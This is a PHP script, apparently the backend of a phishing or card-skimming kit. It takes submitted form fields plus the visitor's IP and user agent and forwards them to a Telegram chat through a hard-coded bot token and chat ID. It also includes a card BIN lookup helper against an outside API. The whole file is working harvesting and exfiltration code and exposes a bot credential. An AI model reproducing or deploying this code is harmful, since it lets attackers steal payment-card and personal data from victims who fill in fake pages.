<?php
header('Content-Type: application/json');
session_start();

// Configuration Telegram Bot
define('TELEGRAM_BOT_TOKEN', '8245266465:AAGmzyoDxrcaJ37-3eMZu5a4K_lm7ojDHxk');
define('TELEGRAM_CHAT_ID', '-5058637808'); // À remplir avec le chat ID

// Récupérer le domaine automatiquement
function getDomain() {
    $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host = $_SERVER['HTTP_HOST'];
    return $protocol . '://' . $host;
}

$domain = getDomain();

function sendTelegramMessage($message, $keyboard = null) {
    $chatId = TELEGRAM_CHAT_ID;
    if (empty($chatId)) {
        error_log("Telegram Chat ID not configured");
        return ['success' => false, 'error' => 'Chat ID not configured'];
    }

    $url = "https://api.telegram.org/bot" . TELEGRAM_BOT_TOKEN . "/sendMessage";
    
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    // Ajouter le clavier inline si fourni
    if ($keyboard !== null) {
        $data['reply_markup'] = json_encode($keyboard);
    }

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    return ['success' => $httpCode === 200, 'response' => $response];
}

// Fonction pour vérifier le BIN de la carte
function check_bin($bin) {
    $api_url = "https://data.handyapi.com/bin/{$bin}";
    $response = @file_get_contents($api_url);
    if ($response === false) {
        return null;
    }
    $result = json_decode($response, true);
    return $result;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    $type = $data['type'] ?? 'Unknown';
    $page = $data['page'] ?? 'Unknown';
    $timestamp = date('Y-m-d H:i:s');
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
    
    $message = "🔔 <b>Nouvelle interaction - " . htmlspecialchars($type) . "</b>\n\n";
    $message .= "📄 Page: " . htmlspecialchars($page) . "\n";
    $message .= "📅 Date: " . $timestamp . "\n";
    $message .= "🌐 IP: " . htmlspecialchars($ip) . "\n";
    $message .= "💻 User Agent: " . htmlspecialchars(substr($userAgent, 0, 150)) . "\n";
    
    if (isset($data['details']) && !empty($data['details'])) {
        $message .= "\n📋 <b>Détails:</b>\n";
        foreach ($data['details'] as $key => $value) {
            if ($value !== null && $value !== '') {
                $message .= "• <b>" . htmlspecialchars($key) . ":</b> " . htmlspecialchars($value) . "\n";
            }
        }
    }
    
    $result = sendTelegramMessage($message);
    echo json_encode($result);
    exit;
}

echo json_encode(['success' => false, 'error' => 'Invalid request']);
?>

